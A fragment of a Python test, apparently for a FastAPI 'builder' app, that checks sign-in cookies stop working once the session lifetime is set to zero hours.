    assert fresh.get("/api/builder/thread").status_code == 200
    monkeypatch.setenv("CHASSIS_BUILDER_SESSION_HOURS", "0")                # sign-ins here do not last
    stale_app = create_builder_app(root / "prod" / "data" / "chassis.db", root, code / "web" / "dist")
    fresh.client = __import__("fastapi.testclient", fromlist=["TestClient"]).TestClient(stale_app, cookies=fresh.client.cookies)
    assert fresh.get("/api/builder/thread").status_code == 401

